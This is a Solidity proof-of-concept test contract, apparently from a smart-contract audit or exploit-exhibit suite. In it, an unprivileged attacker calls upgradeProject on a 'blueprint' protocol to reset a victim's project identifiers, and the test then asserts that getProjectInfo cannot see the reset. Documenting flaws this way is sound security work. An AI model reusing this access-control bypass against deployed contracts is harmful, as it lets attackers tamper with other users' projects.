// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);
        _protocol(address(blueprint));

        // Victim creates a real project with a proposal request.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://server.example");

        // Unprivileged attacker resets the victim's project identifiers.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "attacker could not call upgradeProject");

        // Weak-assumption check: getProjectInfo uses hasProjectNew (requires projects[id].id == 0),
        // so it cannot observe the reset project at all.
        bool observable;
        try blueprint.getProjectInfo(projectId) returns (address, bytes32, bytes32[] memory) {
            observable = true;
        } catch {
            observable = false;
        }
        assertFalse(observable, "getProjectInfo unexpectedly succeeded on existing project");
    }
}
